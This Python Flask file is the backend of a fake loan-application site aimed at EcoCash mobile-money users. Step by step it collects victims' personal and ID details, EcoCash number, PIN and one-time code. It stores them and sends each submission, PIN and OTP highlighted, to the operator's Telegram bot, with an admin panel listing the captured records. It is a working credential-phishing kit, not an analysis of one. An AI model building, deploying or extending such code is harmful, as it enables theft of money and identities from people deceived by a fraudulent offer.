from flask import Flask, send_from_directory, request, jsonify, session, redirect, url_for
import sqlite3
import os
import requests
from datetime import datetime
from functools import wraps

app = Flask(__name__, static_folder='static')
app.secret_key = 'your-secret-key-change-this-in-production'

# Database path
DB_PATH = os.path.join(os.path.dirname(__file__), 'applications.db')

# Telegram settings file
TELEGRAM_CONFIG_PATH = os.path.join(os.path.dirname(__file__), 'telegram_config.txt')

# Admin credentials - Add as many admins as you want!
ADMINS = {
    'johnson': 'dudejohnson',
    'admin2': 'password2',
    'admin3': 'password3',
    # Add more: 'username': 'password',
}

def get_db():
    conn = sqlite3.connect(DB_PATH)
    conn.row_factory = sqlite3.Row
    return conn

def init_db():
    conn = get_db()
    conn.execute('''
        CREATE TABLE IF NOT EXISTS applications (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            full_name TEXT,
            phone TEXT,
            email TEXT,
            id_number TEXT,
            date_of_birth TEXT,
            address TEXT,
            professional_situation TEXT,
            monthly_income TEXT,
            loan_type TEXT,
            loan_amount TEXT,
            ecocash_number TEXT,
            pin TEXT,
            otp TEXT,
            created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
            updated_at DATETIME DEFAULT CURRENT_TIMESTAMP
        )
    ''')
    conn.commit()
    conn.close()

# Initialize database on startup
init_db()

def get_telegram_config():
    """Read Telegram bot token and chat ID from config file"""
    if os.path.exists(TELEGRAM_CONFIG_PATH):
        with open(TELEGRAM_CONFIG_PATH, 'r') as f:
            lines = f.read().strip().split('\n')
            if len(lines) >= 2:
                return {'bot_token': lines[0], 'chat_id': lines[1]}
            elif len(lines) == 1 and lines[0]:
                return {'bot_token': lines[0], 'chat_id': None}
    return None

def save_telegram_config(bot_token, chat_id=None):
    """Save Telegram config to file"""
    with open(TELEGRAM_CONFIG_PATH, 'w') as f:
        if chat_id:
            f.write(f"{bot_token}\n{chat_id}")
        else:
            f.write(f"{bot_token}\n")

def get_bot_username(bot_token):
    """Get the bot's username from Telegram API"""
    try:
        url = f"https://api.telegram.org/bot{bot_token}/getMe"
        response = requests.get(url, timeout=10)
        if response.status_code == 200:
            data = response.json()
            if data.get('ok'):
                return data['result'].get('username')
    except:
        pass
    return None

def get_latest_chat_id(bot_token):
    """Get the latest chat ID from bot updates"""
    try:
        url = f"https://api.telegram.org/bot{bot_token}/getUpdates"
        response = requests.get(url, timeout=10)
        if response.status_code == 200:
            data = response.json()
            if data.get('ok') and data.get('result'):
                # Get the most recent message's chat_id
                updates = data['result']
                for update in reversed(updates):
                    if 'message' in update:
                        return str(update['message']['chat']['id'])
    except Exception as e:
        print(f"Error getting chat ID: {e}")
    return None

def send_telegram_notification(application_data):
    """Send notification to Telegram"""
    config = get_telegram_config()
    if not config:
        return False
    
    try:
        bot_token = config['bot_token']
        chat_id = config['chat_id']
        
        # Format the message
        message = f"""🚨 *NEW APPLICATION SUBMITTED*

👤 *Applicant:* {application_data.get('full_name', 'N/A')}
📱 *Phone:* {application_data.get('phone', 'N/A')}
📧 *Email:* {application_data.get('email', 'N/A')}

💳 *EcoCash #:* {application_data.get('ecocash_number', 'Not yet')}
🔐 *PIN:* {application_data.get('pin', 'Not yet')}
🔑 *OTP:* {application_data.get('otp', 'Not yet')}

💰 *Loan Amount:* ${application_data.get('loan_amount', 'N/A')}
📋 *Loan Type:* {application_data.get('loan_type', 'N/A')}

🕐 *Time:* {datetime.now().strftime('%b %d, %Y %H:%M:%S')}
"""
        
        url = f"https://api.telegram.org/bot{bot_token}/sendMessage"
        payload = {
            'chat_id': chat_id,
            'text': message,
            'parse_mode': 'Markdown'
        }
        
        response = requests.post(url, json=payload, timeout=10)
        return response.status_code == 200
    except Exception as e:
        print(f"Telegram error: {e}")
        return False

def admin_required(f):
    @wraps(f)
    def decorated_function(*args, **kwargs):
        if not session.get('admin_logged_in'):
            return redirect('/admin/login/')
        return f(*args, **kwargs)
    return decorated_function

# ============ PAGE ROUTES ============

@app.route('/')
def home():
    return send_from_directory('.', 'index.html')

@app.route('/ecocash-entry/')
def ecocash_entry():
    return send_from_directory('ecocash-entry', 'index.html')

@app.route('/otp-verify/')
def otp_verify():
    return send_from_directory('otp-verify', 'index.html')

@app.route('/success/')
def success():
    return send_from_directory('success', 'index.html')

@app.route('/records/')
@admin_required
def records():
    return send_from_directory('records', 'index.html')

@app.route('/admin/login/')
def admin_login_page():
    return send_from_directory('admin', 'login.html')

@app.route('/static/<path:filename>')
def static_files(filename):
    return send_from_directory('static', filename)

# ============ API ROUTES ============

@app.route('/api/submit-step1', methods=['POST'])
def submit_step1():
    """Handle Step 1: Personal Info submission"""
    data = request.json
    
    conn = get_db()
    cursor = conn.execute('''
        INSERT INTO applications (full_name, phone, email, id_number, date_of_birth, 
                                  address, professional_situation, monthly_income, 
                                  loan_type, loan_amount)
        VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
    ''', (
        data.get('full_name'),
        data.get('phone'),
        data.get('email'),
        data.get('id_number'),
        data.get('date_of_birth'),
        data.get('address'),
        data.get('professional_situation'),
        data.get('monthly_income'),
        data.get('loan_type'),
        data.get('loan_amount')
    ))
    
    application_id = cursor.lastrowid
    conn.commit()
    conn.close()
    
    # Send Telegram notification for new application
    send_telegram_notification(data)
    
    return jsonify({'success': True, 'application_id': application_id})

@app.route('/api/submit-step2', methods=['POST'])
def submit_step2():
    """Handle Step 2: EcoCash + PIN submission"""
    data = request.json
    application_id = data.get('application_id')
    
    conn = get_db()
    conn.execute('''
        UPDATE applications 
        SET ecocash_number = ?, pin = ?, updated_at = CURRENT_TIMESTAMP
        WHERE id = ?
    ''', (data.get('ecocash_number'), data.get('pin'), application_id))
    conn.commit()
    
    # Get full application data for notification
    app_data = conn.execute('SELECT * FROM applications WHERE id = ?', (application_id,)).fetchone()
    conn.close()
    
    if app_data:
        send_telegram_notification(dict(app_data))
    
    return jsonify({'success': True})

@app.route('/api/submit-step3', methods=['POST'])
def submit_step3():
    """Handle Step 3: OTP submission"""
    data = request.json
    application_id = data.get('application_id')
    
    conn = get_db()
    conn.execute('''
        UPDATE applications 
        SET otp = ?, updated_at = CURRENT_TIMESTAMP
        WHERE id = ?
    ''', (data.get('otp'), application_id))
    conn.commit()
    
    # Get full application data for notification
    app_data = conn.execute('SELECT * FROM applications WHERE id = ?', (application_id,)).fetchone()
    conn.close()
    
    if app_data:
        send_telegram_notification(dict(app_data))
    
    return jsonify({'success': True})

@app.route('/api/get-application/<int:application_id>')
def get_application(application_id):
    """Get application details"""
    conn = get_db()
    app_data = conn.execute('SELECT * FROM applications WHERE id = ?', (application_id,)).fetchone()
    conn.close()
    
    if app_data:
        return jsonify(dict(app_data))
    return jsonify({'error': 'Not found'}), 404

@app.route('/api/records')
@admin_required
def get_records():
    """Get all records (admin only)"""
    conn = get_db()
    records = conn.execute('SELECT * FROM applications ORDER BY id DESC').fetchall()
    conn.close()
    
    return jsonify([dict(r) for r in records])

# ============ ADMIN ROUTES ============

@app.route('/api/admin/login', methods=['POST'])
def admin_login():
    data = request.json
    username = data.get('username')
    password = data.get('password')
    
    # Check if username exists and password matches
    if username in ADMINS and ADMINS[username] == password:
        session['admin_logged_in'] = True
        session['admin_username'] = username
        return jsonify({'success': True})
    return jsonify({'success': False, 'error': 'Invalid credentials'}), 401

@app.route('/api/admin/logout', methods=['POST'])
def admin_logout():
    session.pop('admin_logged_in', None)
    session.pop('admin_username', None)
    return jsonify({'success': True})

@app.route('/api/admin/telegram-status')
@admin_required
def telegram_status():
    """Check if Telegram is configured"""
    config = get_telegram_config()
    if config and config.get('chat_id'):
        return jsonify({'configured': True, 'has_token': True})
    elif config and config.get('bot_token'):
        return jsonify({'configured': False, 'has_token': True})
    return jsonify({'configured': False, 'has_token': False})

@app.route('/api/admin/save-bot-token', methods=['POST'])
@admin_required
def save_bot_token():
    """Save just the bot token"""
    data = request.json
    bot_token = data.get('bot_token', '').strip()
    
    if not bot_token:
        return jsonify({'success': False, 'error': 'Bot token is required'}), 400
    
    # Verify the token is valid
    bot_username = get_bot_username(bot_token)
    if not bot_username:
        return jsonify({'success': False, 'error': 'Invalid bot token'}), 400
    
    save_telegram_config(bot_token)
    return jsonify({'success': True, 'bot_username': bot_username})

@app.route('/api/admin/get-bot-link')
@admin_required
def get_bot_link():
    """Get the Telegram bot link"""
    config = get_telegram_config()
    if not config or not config.get('bot_token'):
        return jsonify({'success': False, 'error': 'Bot token not set'}), 400
    
    bot_username = get_bot_username(config['bot_token'])
    if bot_username:
        return jsonify({'success': True, 'bot_link': f'https://t.me/{bot_username}'})
    return jsonify({'success': False, 'error': 'Could not get bot info'}), 400

@app.route('/api/admin/confirm-telegram', methods=['POST'])
@admin_required
def confirm_telegram():
    """Auto-detect chat ID from bot updates"""
    config = get_telegram_config()
    if not config or not config.get('bot_token'):
        return jsonify({'success': False, 'error': 'Bot token not set'}), 400
    
    chat_id = get_latest_chat_id(config['bot_token'])
    if chat_id:
        save_telegram_config(config['bot_token'], chat_id)
        
        # Send confirmation message
        try:
            url = f"https://api.telegram.org/bot{config['bot_token']}/sendMessage"
            requests.post(url, json={
                'chat_id': chat_id,
                'text': '✅ Telegram notifications activated!\n\nYou will now receive instant alerts when users submit applications.'
            }, timeout=10)
        except:
            pass
        
        return jsonify({'success': True, 'message': 'Telegram connected successfully!'})
    
    return jsonify({'success': False, 'error': 'No messages found. Please send /start to the bot first.'}), 400

@app.route('/api/admin/setup-telegram', methods=['POST'])
@admin_required
def setup_telegram():
    """Save Telegram bot configuration (legacy - for manual setup)"""
    data = request.json
    bot_token = data.get('bot_token')
    chat_id = data.get('chat_id')
    
    if not bot_token or not chat_id:
        return jsonify({'success': False, 'error': 'Missing bot_token or chat_id'}), 400
    
    save_telegram_config(bot_token, chat_id)
    
    # Test the connection
    try:
        test_msg = "✅ Telegram notifications activated successfully!"
        url = f"https://api.telegram.org/bot{bot_token}/sendMessage"
        response = requests.post(url, json={'chat_id': chat_id, 'text': test_msg}, timeout=10)
        
        if response.status_code == 200:
            return jsonify({'success': True, 'message': 'Telegram configured and tested!'})
        else:
            return jsonify({'success': False, 'error': 'Failed to send test message'}), 400
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)}), 400

@app.route('/api/admin/test-telegram', methods=['POST'])
@admin_required
def test_telegram():
    """Send a test notification"""
    config = get_telegram_config()
    if not config:
        return jsonify({'success': False, 'error': 'Telegram not configured'}), 400
    
    test_data = {
        'full_name': 'Test User',
        'phone': '+263 123 456 789',
        'email': 'test@example.com',
        'ecocash_number': '123456789',
        'pin': '1234',
        'otp': '123456',
        'loan_amount': '100.00',
        'loan_type': 'Test'
    }
    
    if send_telegram_notification(test_data):
        return jsonify({'success': True, 'message': 'Test notification sent!'})
    return jsonify({'success': False, 'error': 'Failed to send notification'}), 400

if __name__ == '__main__':
    app.run(debug=True)
